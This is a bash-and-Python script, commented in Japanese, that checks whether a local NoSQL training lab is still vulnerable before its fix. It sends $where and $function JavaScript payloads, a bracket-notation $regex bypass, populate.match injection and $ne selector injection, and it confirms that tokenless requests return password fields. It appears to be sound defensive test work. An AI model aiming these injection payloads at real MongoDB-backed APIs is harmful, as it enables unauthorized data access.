#!/usr/bin/env bash
# 修正前の main ブランチで、4つの観点の欠陥が実際に起きることを確かめる（127.0.0.1 の演習環境専用）。
# 時間を止める検証や、値を1文字ずつ取り出す処理は含まない。各経路に1回ずつ問い合わせを送り、
# サーバー側の JavaScript で絞り込まれた結果が返るか（実行されたか）だけを見る。
set -euo pipefail

cd "$(dirname "$0")/.."
PORT="${LAB_PORT:-27280}"
BASE_URL="http://127.0.0.1:${PORT}"
export BASE_URL

for cmd in curl python3 docker; do
  if ! command -v "$cmd" >/dev/null 2>&1; then
    echo "ERROR: required command not found: ${cmd}" >&2
    exit 1
  fi
done

mongo_eval() {
  docker compose exec -T db sh -c 'mongosh --quiet -u "$MONGO_INITDB_ROOT_USERNAME" -p "$MONGO_INITDB_ROOT_PASSWORD" --authenticationDatabase admin lab_directory --eval "$1"' _ "$1"
}

echo "=== [0] Waiting for service readiness (${BASE_URL}/ready) ==="
ready_ok=0
for _ in $(seq 1 60); do
  resp="$(curl -fsS -m 2 "${BASE_URL}/ready" 2>/dev/null || true)"
  if printf '%s' "$resp" | python3 -c 'import sys,json; d=json.load(sys.stdin); sys.exit(0 if d.get("service")=="jusnity-nosql-operator-lab" and d.get("seed")=="directory-v1" else 1)' 2>/dev/null; then
    ready_ok=1
    break
  fi
  sleep 1
done
if [[ "$ready_ok" -ne 1 ]]; then
  echo "ERROR: jusnity-nosql-operator-lab did not become ready on ${BASE_URL} (another service on this port?)" >&2
  exit 1
fi

state="$(mongo_eval 'print([db.members.countDocuments(), db.teams.countDocuments(), db.api_tokens.countDocuments(), db.query_audit_logs.countDocuments()].join(","))' 2>/dev/null | tail -n 1 || true)"
if [[ "$state" != "6,3,3,0" ]]; then
  echo "ERROR: lab data is not in its initial state (members,teams,api_tokens,query_audit_logs = '${state}', expected 6,3,3,0)." >&2
  echo "       Run 'docker compose down -v' and 'docker compose up -d --build', then run this script again." >&2
  exit 3
fi
echo "  ready (initial data: members=6, teams=3, api_tokens=3, query_audit_logs=0)"

python3 - <<'PY'
import json, os, sys, urllib.error, urllib.parse, urllib.request

BASE = os.environ["BASE_URL"]
VIEWER = "lab-token-viewer-0001"   # 教材用の固定トークン（修正前は送っても送らなくても同じ）


def get(path, params=None, token=VIEWER, raw_auth=None):
    url = BASE + path + ("?" + urllib.parse.urlencode(params) if params else "")
    req = urllib.request.Request(url)
    if raw_auth is not None:
        req.add_header("Authorization", raw_auth)
    elif token:
        req.add_header("Authorization", f"Bearer {token}")
    try:
        with urllib.request.urlopen(req, timeout=10) as r:
            return r.status, json.loads(r.read().decode("utf-8"))
    except urllib.error.HTTPError as e:
        body = e.read().decode("utf-8")
        try:
            return e.code, json.loads(body)
        except ValueError:
            return e.code, body


def codes(items):
    return sorted(x.get("member_code") for x in items) if isinstance(items, list) else None


def fail(msg):
    sys.exit(f"FAIL: {msg}")


def expect_codes(label, params, want, prefix="REPRODUCED"):
    st, body = get("/api/v1/members", {**params, "select": "member_code"})
    if st != 200 or codes(body) != want:
        fail(f"{label}: expected HTTP 200 with {want}, got {st} {body}")
    print(f"{prefix} {label}: HTTP 200 -> {want}")


print("=== [1] Layer 1: the query parameter accepts server-side JavaScript operators (JSON string and bracket notation) ===")
# 対照：等値の検索（正常系）
expect_codes("control (equality search)", {"query": json.dumps({"dept": "開発部"}, ensure_ascii=False)}, ["M-003", "M-004"], prefix="CONTROL OK")
# JSON の文字列で $where。等値では書けない「member_code の末尾が 3」という JavaScript の条件で絞り込まれる
expect_codes("$where (JSON string)", {"query": json.dumps({"$where": "this.member_code.slice(-1) === '3'"})}, ["M-003"])
# ブラケット記法で $where（Express 4 の既定の解析でオブジェクトになる）
expect_codes("$where (bracket notation)", {"query[$where]": "this.member_code.slice(-1) === '2'"}, ["M-002"])
# $and の中の $expr に入れた $function（入れ子）
expect_codes("$function nested in $and/$expr", {"query": json.dumps({"$and": [{"dept": "総務部"}, {"$expr": {"$function": {
    "body": "function(c){ return c.slice(-1) === '5'; }", "args": ["$member_code"], "lang": "js"}}}]})}, ["M-005"])
# 正規表現は「禁止」の設定だが、検査は文字列に "$regex" を含むかだけ。JSON では止まり、ブラケット記法では通る
st, body = get("/api/v1/members", {"query": json.dumps({"name": {"$regex": "^山田"}}), "select": "member_code"})
if st != 400:
    fail(f"$regex as JSON string was expected to be refused by the substring check (400), got {st} {body}")
print("  $regex as JSON string -> HTTP 400 (the only operator that is checked)")
expect_codes("$regex bypass (bracket notation)", {"query[name][$regex]": "^山田"}, ["M-001"])

print("=== [2] Layer 2: populate.match is a second channel for the same operators ===")
fn_lead = {"$expr": {"$function": {"body": "function(r){ return r === 'lead'; }", "args": ["$role"], "lang": "js"}}}
st, body = get("/api/v1/teams", {"populate": json.dumps({"path": "members", "match": fn_lead, "select": "member_code"}), "select": "team_code members"})
got = {t["team_code"]: codes(t["members"]) for t in body} if st == 200 and isinstance(body, list) else None
if got != {"T-01": ["M-001"], "T-02": ["M-003"], "T-03": ["M-005"]}:
    fail(f"populate.match with $function (JSON string): expected only leads per team, got {st} {body}")
print(f"REPRODUCED populate.match $function (JSON string): HTTP 200 -> {got}")
st, body = get("/api/v1/teams", {
    "populate[path]": "members",
    "populate[match][$expr][$function][body]": "function(r){ return r === 'member'; }",
    "populate[match][$expr][$function][args][0]": "$role",
    "populate[match][$expr][$function][lang]": "js",
    "populate[select]": "member_code",
    "select": "team_code members",
})
got = {t["team_code"]: codes(t["members"]) for t in body} if st == 200 and isinstance(body, list) else None
if got != {"T-01": ["M-002"], "T-02": ["M-004"], "T-03": ["M-006"]}:
    fail(f"populate.match with $function (bracket notation): expected only members per team, got {st} {body}")
print(f"REPRODUCED populate.match $function (bracket notation): HTTP 200 -> {got}")
nested = {"path": "team", "select": "team_code", "populate": {"path": "members", "select": "member_code", "match": {"$expr": {"$function": {
    "body": "function(c){ return c.slice(-1) === '4'; }", "args": ["$member_code"], "lang": "js"}}}}}
st, body = get("/api/v1/members", {"query": json.dumps({"member_code": "M-003"}), "populate": json.dumps(nested), "select": "member_code team"})
if st != 200 or not isinstance(body, list) or len(body) != 1 or codes(body[0].get("team", {}).get("members")) != ["M-004"]:
    fail(f"nested populate.match with $function: expected M-004 only, got {st} {body}")
print("REPRODUCED nested populate.match $function: HTTP 200 -> ['M-004']")

print("=== [3] Layer 3: query selector injection is not neutralized, and the database runs server-side JavaScript ===")
expect_codes("$ne injection (JSON string)", {"query": json.dumps({"email": {"$ne": "nobody@example.invalid"}})}, ["M-001", "M-002", "M-003", "M-004", "M-005", "M-006"])
expect_codes("$ne injection (bracket notation)", {"query[email][$ne]": "nobody@example.invalid"}, ["M-001", "M-002", "M-003", "M-004", "M-005", "M-006"])

print("=== [4] Layer 4: the REST endpoints need no token, and responses include the password field ===")
for label, kw in (("no Authorization header", {"token": None}), ("empty Bearer", {"raw_auth": "Bearer "}),
                  ("wrong token", {"token": "lab-token-wrong-9999"}), ("retired token", {"token": "lab-token-viewer-0000"})):
    st, body = get("/api/v1/members", **kw)
    if st != 200 or not isinstance(body, list) or len(body) != 6:
        fail(f"{label}: expected the member list (HTTP 200, 6 rows), got {st} {body}")
    if not all("password" in m for m in body):
        fail(f"{label}: expected the password field in every row, got {body}")
    print(f"REPRODUCED {label}: HTTP 200, 6 rows, every row has a password field")
st, body = get("/api/v1/teams", {"populate": "members"}, token=None)
populated = []
if st == 200 and isinstance(body, list) and all(isinstance(t, dict) and isinstance(t.get("members"), list) for t in body):
    populated = [m for t in body for m in t["members"]]
if (len(populated) != 6 or not all(isinstance(m, dict) for m in populated)
        or codes(populated) != ["M-001", "M-002", "M-003", "M-004", "M-005", "M-006"]
        or not all("password" in m for m in populated)):
    fail(f"populate=members without a token: expected 6 populated members (M-001..M-006), each with a password field, got {st} {body}")
print("REPRODUCED populate=members without a token: 6 populated members, every one has a password field")
PY

js_enabled="$(mongo_eval 'print(db.members.find({$where: "return true"}).itcount())' 2>&1 | tail -n 1 || true)"
if [[ "$js_enabled" != "6" ]]; then
  echo "FAIL: expected the database itself to evaluate \$where (6 rows), got '${js_enabled}'" >&2
  exit 1
fi
echo "REPRODUCED Layer 3 (database): server-side JavaScript is enabled (\$where evaluated directly in the database -> 6 rows)"

echo "=== [5] Layers 1-2: refused or accepted operators are not recorded ==="
audit_after="$(mongo_eval 'print(db.query_audit_logs.countDocuments())' 2>/dev/null | tail -n 1 || true)"
if [[ "$audit_after" != "0" ]]; then
  echo "FAIL: expected no records in query_audit_logs on vulnerable main, got '${audit_after}'" >&2
  exit 1
fi
echo "REPRODUCED: 8 requests with \$where/\$function/\$regex, query_audit_logs rows = 0"
echo "ALL VULNERABILITY REPRODUCTION CHECKS PASSED"
